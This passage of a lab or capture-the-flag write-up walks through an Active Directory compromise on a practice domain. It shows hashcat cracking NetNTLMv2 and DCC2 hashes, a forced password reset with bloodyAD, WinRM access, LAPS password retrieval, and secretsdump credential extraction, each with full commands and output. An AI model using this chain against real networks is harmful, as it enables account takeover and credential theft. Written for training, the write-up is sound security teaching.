Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 904 MB (2604 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

INTRANETSVC::LUMONS:12558896[REDACTED]:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: INTRANETSVC::LUMONS:12558896[REDACTED]:[REDACTED]
Time.Started.....: Sun Dec  6 16:21:21 2026 (1 sec)
Time.Estimated...: Sun Dec  6 16:21:22 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........: 22099.1 kH/s (2.71ms) @ Accel:762 Loops:1 Thr:64 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 11704320/14344385 (81.60%)
Rejected.........: 0/11704320 (0.00%)
Restore.Point....: 10241280/14344385 (71.40%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: alexmontano -> 89093071540
Hardware.Mon.#01.: Temp: 40c Util: 19% Core:1425MHz Mem:7001MHz Bus:8

Started: Sun Dec  6 16:21:21 2026
Stopped: Sun Dec  6 16:21:22 2026
```


The BloodHound graph showed that `IntranetSvc` had `ForceChangePassword` rights over multiple users. I focused on `MarkS` because the earlier command-injection access confirmed that a corresponding user profile existed on the intranet host.

![bh_2](/assets/img/posts/lumon/bh2.png)



```powershell
Pinging 127.0.0.1 with 32 bytes of data:
Reply from 127.0.0.1: bytes=32 time<1ms TTL=128

Ping statistics for 127.0.0.1:
    Packets: Sent = 1, Received = 1, Lost = 0 (0% loss),
Approximate round trip times in milli-seconds:
    Minimum = 0ms, Maximum = 0ms, Average = 0ms
Folder PATH listing for volume Windows
Volume serial number is 7EC2-1A39
C:\USERS
+---Administrator
+---harmonyc
+---hellye
+---intranetsvc
|   +---Contacts
|   +---Desktop
|   |       
|   |       
|   +---Documents
|   +---Downloads
|   +---Favorites
|   |   |   Bing.url
|   |   |   
|   |   \---Links
|   +---Links
|   |       Desktop.lnk
|   |       Downloads.lnk
|   |       
|   +---Music
|   +---Pictures
|   +---Saved Games
|   +---Searches
|   \---Videos
+---localadmin
+---MarkS
\---Public
    +---Documents
    +---Downloads
    +---Music
    +---Pictures
    \---Videos
```


### Resetting MarkS's Password

Using the `ForceChangePassword` permission, I reset MarkS's password to a value I chose, then verified that the new credentials worked over WinRM.
```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ bloodyAD --host DC01.lumons.hacksmarter -i 10.0.24.49 -u INTRANETSVC -p '[REDACTED]' -d lumons.hacksmarter set password MARKS Password123
[+] Password changed successfully!
```


```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ nxc winrm 10.0.17.122 -u 'MARKS' -p 'Password123'
WINRM       10.0.17.122     5985   INTRANET         [*] Windows 11 / Server 2025 Build 26100 (name:INTRANET) (domain:lumons.hacksmarter)
WINRM       10.0.17.122     5985   INTRANET         [+] lumons.hacksmarter\MARKS:Password123 (Pwn3d!)
```

The WinRM authentication succeeded, providing a remote session as `MarkS`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ evil-winrm-py -i 10.0.17.122 -u 'MARKS' -p 'Password123'
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.0.17.122:5985' as 'MARKS'
evil-winrm-py PS C:\Users\MarkS\Documents> cd ..
evil-winrm-py PS C:\Users\MarkS> whoami /groups

GROUP INFORMATION
-----------------

Group Name                             Type             SID                                            Attributes
====================================== ================ ============================================== ==================================================
Everyone                               Well-known group S-1-1-0                                        Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users           Alias            S-1-5-32-555                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Management Users        Alias            S-1-5-32-580                                   Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545                                   Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NETWORK                   Well-known group S-1-5-2                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11                                       Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15                                       Mandatory group, Enabled by default, Enabled group
LUMONS\LapsAdmins                      Group            S-1-5-21-2415474065-2758488157-2192222713-1110 Mandatory group, Enabled by default, Enabled group
LUMONS\Microdata Refinement            Group            S-1-5-21-2415474065-2758488157-2192222713-1109 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10                                    Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192
```

The `LapsAdmins` membership stood out because it suggested that the account might be authorized to retrieve LAPS-managed credentials.

### User Flag and LAPS Enumeration

I first located the user flag in MarkS's desktop directory. I then queried Active Directory for LAPS passwords.
```zsh
evil-winrm-py PS C:\Users\MarkS> tree /f /a
Folder PATH listing for volume Windows
Volume serial number is 7EC2-1A39
C:.
+---Contacts
+---Desktop
|       user.txt
|
+---Documents
+---Downloads
+---Favorites
|   |   Bing.url
|   |
|   \---Links
+---Links
|       Desktop.lnk
|       Downloads.lnk
|
+---Music
+---Pictures
+---Saved Games
+---Searches
\---Videos
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ nxc ldap 10.0.24.49 -u 'MARKS' -p 'Password123' -M laps
LDAP        10.0.24.49      389    DC01             [*] Windows 11 / Server 2025 Build 26100 (name:DC01) (domain:lumons.hacksmarter) (signing:Enforced) (channel binding:When Supported)
LDAP        10.0.24.49      389    DC01             [+] lumons.hacksmarter\MARKS:Password123
LAPS        10.0.24.49      389    DC01             [*] Getting LAPS Passwords
LAPS        10.0.24.49      389    DC01             Computer:INTRANET$ User:localadmin      Password:[REDACTED]
```

The returned password belonged to the local `localadmin` account on the intranet host, giving me local administrative access.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$  nxc rdp 10.0.17.122 -u 'localadmin' -p '[REDACTED]' --local-auth
RDP         10.0.17.122     3389   INTRANET         [*] Windows 11 / Server 2025 Build 26100 (name:INTRANET) (domain:INTRANET) (nla:True)
RDP         10.0.17.122     3389   INTRANET         [+] INTRANET\localadmin:[REDACTED] (Pwn3d!)
```

I verified the local administrator credentials over RDP and established an interactive session then added marks to the local admins group.
![rdp81](/assets/img/posts/lumon/rdp_1.png)

With administrative access on the intranet host, I used `secretsdump` to extract locally cached credential material. The output included a DCC2 entry for `hellye`.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ impacket-secretsdump 'marks:Password123'@10.0.17.122
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x75cd45c6e810aa97afd0d7afcc47e603
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
[SNIPPED]
LUMONS.HACKSMARTER/hellye:$DCC2$10240#hellye#62da21b55a047cda[REDACTED]: (2025-11-07 01:31:10+00:00)
[SNIPPED]
```




BloodHound showed that `hellye` was a member of the Domain Admins group. I attempted to recover the cached password using Hashcat.

![bh_3](/assets/img/posts/lumon/bh3.png)

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Lumon]
└─$ hashcat '$DCC2$10240#hellye#62da21b55a047cda[REDACTED]' /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting in autodetect mode

Successfully initialized the NVIDIA main driver CUDA runtime library.

Failed to initialize NVIDIA RTC library.

* Device #1: CUDA SDK Toolkit not installed or incorrectly installed.
             CUDA SDK Toolkit required for proper device support and utilization.
             For more information, see: https://hashcat.net/faq/wrongdriver
             Falling back to OpenCL runtime.

nvmlDeviceGetFanSpeed(): Not Supported

OpenCL API (OpenCL 3.0 CUDA 13.2.88) - Platform #1 [NVIDIA Corporation]
=======================================================================
* Device #01: NVIDIA GeForce RTX 3060 Laptop GPU, 5806/5806 MB (1451 MB allocatable), 30MCU

Hash-mode was not specified with -m. Attempting to auto-detect hash mode.
The following mode was auto-detected as the only one matching your input hash:

2100 | Domain Cached Credentials 2 (DCC2), MS Cache 2 | Operating System

NOTE: Auto-detect is best effort. The correct hash-mode is NOT guaranteed!
Do NOT report auto-detect issues unless you are certain of the hash type.

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Single-Hash
* Single-Salt
* Slow-Hash-SIMD-LOOP

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 903 MB (4646 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$DCC2$10240#hellye#62da21b55a047cda[REDACTED]:[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 2100 (Domain Cached Credentials 2 (DCC2), MS Cache 2)
Hash.Target......: $DCC2$10240#hellye#62da21b55a047cda[REDACTED]
Time.Started.....: Sun Dec  6 20:04:48 2026 (7 secs)
Time.Estimated...: Sun Dec  6 20:04:55 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   268.9 kH/s (9.97ms) @ Accel:3 Loops:640 Thr:512 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2119680/14344385 (14.78%)
Rejected.........: 0/2119680 (0.00%)
Restore.Point....: 2073600/14344385 (14.46%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:9600-10239
Candidate.Engine.: Device Generator
Candidates.#01...: ace1scool -> LUV4ALL
Hardware.Mon.#01.: Temp: 53c Util: 94% Core:1612MHz Mem:7001MHz Bus:8

Started: Sun Dec  6 20:04:42 2026
Stopped: Sun Dec  6 20:04:56 2026
```


The DCC2 hash was successfully cracked.


## Domain Compromise

### Administrator Access and Root Flag

Using the recovered `hellye` credentials, I connected to the domain controller over RDP and located `root.txt` in the Administrator desktop directory.

```zsh
PS C:\Users> tree /f /a
Folder PATH listing for volume Windows
Volume serial number is 7EC2-1A39
C:.
+---Administrator
|   +---Contacts
|   +---Desktop
|   |       root.txt
|   |
|   +---Documents
|   +---Downloads
|   +---Favorites
|   |   |   Bing.url
|   |   |
|   |   \---Links
|   +---Links
|   |       Desktop.lnk
|   |       Downloads.lnk
|   |
|   +---Music
|   +---Pictures
|   +---Saved Games
|   +---Searches
|   |       winrt--{S-1-5-21-2415474065-2758488157-2192222713-500}-.searchconnector-ms
|   |
|   \---Videos
+---hellye
|   +---Contacts
|   +---Desktop
|   +---Documents
|   +---Downloads
|   +---Favorites
|   |   |   Bing.url
|   |   |
|   |   \---Links
|   +---Links
|   |       Desktop.lnk
|   |       Downloads.lnk
|   |
|   +---Music
|   +---Pictures
|   +---Saved Games
|   +---Searches
|   |       winrt--{S-1-5-21-2415474065-2758488157-2192222713-1105}-.searchconnector-ms
|   |
|   \---Videos
\---Public
    +---Documents
    +---Downloads
    +---Music
    +---Pictures
    \---Videos
```